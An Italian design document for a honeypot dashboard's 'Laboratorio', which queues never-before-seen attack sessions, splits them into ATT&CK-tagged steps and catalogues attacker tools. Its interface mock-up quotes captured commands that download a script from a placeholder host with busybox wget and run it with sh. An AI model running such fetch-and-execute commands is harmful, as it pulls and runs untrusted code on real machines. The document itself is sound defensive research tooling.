# Laboratorio: studiare e catalogare gli attacchi nuovi — design

Data: 2026-12-22 · Stato: **approvato il 2026-12-22**, da realizzare · Base: v1.25.1

## Perché

La dashboard riconosce già i *comportamenti* (specie), gli *obiettivi* (intent) e i *gruppi di IP* (famiglie). Tutto però è automatico e basato su regole scritte prima: un attacco davvero diverso finisce nella categoria più vicina e nessuno se ne accorge.

**Obiettivo:** far emergere ciò che è diverso, dare a chi usa la dashboard gli strumenti per studiarlo, e conservare il risultato in un catalogo. Il gioco premia la ricerca fatta bene, non i clic.

**Non obiettivi:** eseguire o scaricare malware, contattare server degli attaccanti, inviare segnalazioni in automatico, decidere ban.

## La prova sui dati veri

Prototipo in sola lettura sui registri dal 14 al 22 dicembre (l'ultimo giorno è parziale).

| Passaggio | Quantità |
|---|---|
| Comandi e azioni con contenuto | 9.005 |
| Visite (stesso IP e trappola, pausa massima 30 minuti) | 1.211 |
| **Reperti** proposti dalla coda | **35** |
| di cui doppioni, contati a mano | 8 |
| di cui falsi, contati a mano | 2 |
| **Reperti utili** | **circa 25** |

- Primo giorno 9 reperti, secondo 8, poi **da 1 a 4 al giorno**: una quantità che si può studiare a mano.
- Vengono da SSH (22), Redis (4), Docker (4), Telnet (3), Ethereum (1) e ADB (1).
- La soglia di somiglianza conta poco: con 0,5 / 0,6 / 0,7 escono 30 / 35 / 36 reperti. Si parte da **0,6**.
- I doppioni hanno due cause, entrambe correggibili: password casuali in `echo … | passwd` e nomi casuali in `scp -t`.

Il conteggio a mano è di una sola persona su un campione piccolo: è un'indicazione, non una misura di precisione.

## Parole

| Termine | Significato |
|---|---|
| **Reperto** | Una visita con almeno un frammento mai visto. È l'unità da studiare. |
| **Ceppo** | Uno strumento o script riconoscibile, a cui l'utente dà un nome. |
| **Variante** | Un reperto simile a un ceppo noto, ma non identico. |

*Specie* e *famiglia* restano come sono: la prima dice come si comporta un attaccante, la seconda quali IP sono collegati. Il ceppo dice **quale strumento usano**.

"Nuovo" vuol dire sempre **nuovo per questo server**. L'interfaccia non scrive mai "scoperta mondiale".

## Cosa vede l'utente

```text
LABORATORIO                                    3 da studiare · 12 ceppi

● NUOVO      Redis   oggi 16:06    scrive un cron che sceglie il binario
                                   in base al processore
◐ VARIANTE   SSH     oggi 10:01    simile a "Nome del ceppo": 2 righe diverse
● NUOVO      ADB     oggi 15:11    scarica uno script e lo avvia

──────────── AUTOPSIA ────────────
1  cd /data/local/tmp/                    [ Preparazione    v ]
2  busybox wget http://<IP>/adb.sh        [ Download        v ]
3  sh adb.sh                              [ Esecuzione      v ]

Verdetto   ( ) Ceppo nuovo   ( ) Variante di …   ( ) Rumore
Nome       [                    ]     Note [                     ]
Fonti      [ link a ciò che hai trovato in rete, facoltativo     ]
```

1. **Coda.** Ordinata per interesse. Ogni voce dice **perché** è lì.
2. **Autopsia.** Il testo diviso in passi. Per ogni passo si sceglie una tecnica da un elenco breve. Per le varianti, il confronto riga per riga con il ceppo più vicino.
3. **Verdetto.** Ceppo nuovo, variante o rumore. "Rumore" insegna alla coda a non riproporre quella forma.
4. **Catalogo.** Una scheda per ceppo: nome, note, fonti, tecniche, prima e ultima comparsa, varianti, trappole e IP. Si può cercare e correggere.

### Tecniche

Etichette semplici, ognuna collegata a un identificativo MITRE ATT&CK: ricognizione (T1082), download (T1105), esecuzione da shell (T1059.004), cron (T1053.003), chiavi SSH (T1098.004), blocco dell'accesso ad altri (T1531), cancellazione cronologia (T1070.003), cancellazione file (T1070.004), file nascosti (T1564.001), offuscamento (T1027), furto di credenziali nei file (T1552.001), uscita dal container (T1611), uso delle risorse (T1496), più "altro". Gli identificativi vanno ricontrollati sul sito MITRE quando si scrive il codice.

Il sistema **non suggerisce la risposta prima del verdetto**. Dopo mostra dove le regole esistenti (intent) erano d'accordo o no.

### Impronta

Ogni tecnica appartiene a una fase, e ogni fase ha un colore: guardarsi intorno, portare ed eseguire, restare, nascondersi, guadagnare, altro. La sequenza dei passi diventa una **barra colorata**, l'impronta del ceppo, visibile nell'autopsia e nel catalogo. Due barre simili sono un indizio di parentela, non una prova.

### Differenze dall'anteprima

L'anteprima approvata aveva titoli scritti a mano ("Cron job that picks a binary…"). Senza AI il sistema non può scriverli: la coda mostra **la prima riga nuova del reperto**. Un titolo automatico suggerirebbe anche la risposta.

## Come funziona la coda

1. **Raccolta.** Comandi della shell e azioni delle trappole, raggruppati per visita.
2. **Normalizzazione.** IP, numeri, codici lunghi, password impostate e nomi casuali diventano segnaposto.
3. **Filtro.** Contano solo i frammenti che *fanno* qualcosa: scaricano, eseguono, restano, cancellano, cambiano password, escono dal container.
4. **Confronto.** Somiglianza tra insiemi di parole (Jaccard) con i frammenti già visti nella stessa trappola. Sotto 0,6 è nuovo. Tra 0,6 e identico è una variante solo se somiglia a un ceppo del catalogo. Identico è un **avvistamento**.
5. **Raggruppamento.** I frammenti nuovi della stessa visita formano un solo reperto.

Niente AI: è gratis, immediato, ripetibile, e il testo degli attaccanti non può ingannarla con delle istruzioni.

## Approcci

| Approccio | Pro | Contro |
|---|---|---|
| **A. Dentro `brain`, con regole** (proposto) | Riceve già tutti gli eventi, nessun servizio in più, risultati ripetibili | Riconosce forme, non significati |
| B. Servizio separato che rilegge i registri | Isolato dalla dashboard | Un processo in più e lettura doppia dei registri |
| C. Classificazione con l'AI | Capisce anche testi molto diversi | Costa, cambia risposta, può essere manipolata, toglie il gusto della ricerca |

## Gioco

- **XP agli avvistamenti:** quando un ceppo battezzato dall'utente **ricompare davvero**, al massimo una volta al giorno per ceppo. Valore iniziale: 60 XP.
- **Piccolo premio allo studio:** un'autopsia completa, con tecniche e verdetto. Valore iniziale: 20 XP. "Rumore" non dà XP.
- **Obiettivi:** primo ceppo, 10 ceppi, un ceppo visto da 10 IP, un ceppo visto in due trappole diverse.
- Correggere un errore non toglie punti: un catalogo giusto vale più del punteggio.

## Dati e sicurezza

- **Il testo intero va salvato a parte.** Oggi `brain` accorcia ogni comando a 200 caratteri (`main.go`), troppo pochi per uno script. Anche `lures` taglia: 600 byte per azione, 4.096 per i payload. Il Laboratorio legge l'evento prima del taglio e tiene fino a 16 KB per reperto, segnando se manca qualcosa.
- Anche la trappola Docker accorcia il comando prima di scriverlo nel registro (`lures/docker.go`): il limite va alzato, altrimenti quei reperti restano incompleti.
- **File nuovo `lab.json`**, separato da `state.json`: se si rovina, il resto continua a funzionare.
- **Limiti contro chi prova a riempire la coda:** 3 reperti al giorno per IP, 20 al giorno in tutto, 200 in attesa, 5.000 frammenti ricordati. Ciò che viene scartato è contato e mostrato.
- I testi sono dati ostili: mostrati solo come testo, mai come HTML, con i caratteri invisibili resi visibili e i link non cliccabili.
- Le password impostate dagli attaccanti sono mascherate, come già nel dossier.
- Solo nella dashboard privata. **Niente sulla pagina pubblica** in questa versione.
- Le API nuove usano la stessa autenticazione di quelle esistenti.
- Il catalogo contiene dati raccolti: non va mai nel repository.

## Primo avvio

Legge i registri ancora presenti, così il Laboratorio non parte vuoto. I registri vengono conservati per 14 rotazioni giornaliere: quelli del 14 dicembre **spariranno verso fine mese**. Se il lavoro parte dopo, i primi reperti vanno persi, a meno di metterne da parte una copia sul server.

## Errori

- `lab.json` illeggibile: viene messo da parte con un altro nome, il Laboratorio riparte vuoto e la dashboard lo dice.
- Salvataggio di un verdetto fallito: il testo scritto dall'utente resta nella pagina.
- Reperto già chiuso in un'altra scheda del browser: avviso, nessuna sovrascrittura.

## Test

- Normalizzazione: due script uguali con IP, password e nomi diversi danno la stessa forma.
- Coda: nuovo, variante, avvistamento e rumore, ognuno con un caso.
- I due errori visti nella prova: `rpc_modules` di Ethereum e un container che esegue solo `sleep` **non** devono diventare reperti.
- Limiti: mille reperti dallo stesso IP non riempiono la coda.
- Testo ostile: HTML, caratteri di controllo e scritture da destra a sinistra restano innocui.
- XP: due avvistamenti nello stesso giorno contano una volta.
- Pagina pubblica: nessun dato del Laboratorio.
- Tutti i dati di prova sono inventati, con IP RFC 5737.

## Consegna

1. **Prima versione:** coda, autopsia, catalogo, XP agli avvistamenti.
2. **Seconda:** firme. L'utente sceglie i tratti che identificano un ceppo e il sistema mostra quante visite passate riconosce e quante per sbaglio.
3. **Più avanti, se serve:** esportazione delle schede per il blog e regole da condividere, sempre dopo una scelta dell'utente.

## Scelte approvate

- Il nome **Laboratorio** ("Lab" nella dashboard, che è in inglese).
- Una **pagina propria**, come quella dei grafici, invece di un'altra sezione nella pagina principale già lunga.
- L'AI resta fuori del tutto dalla prima versione.
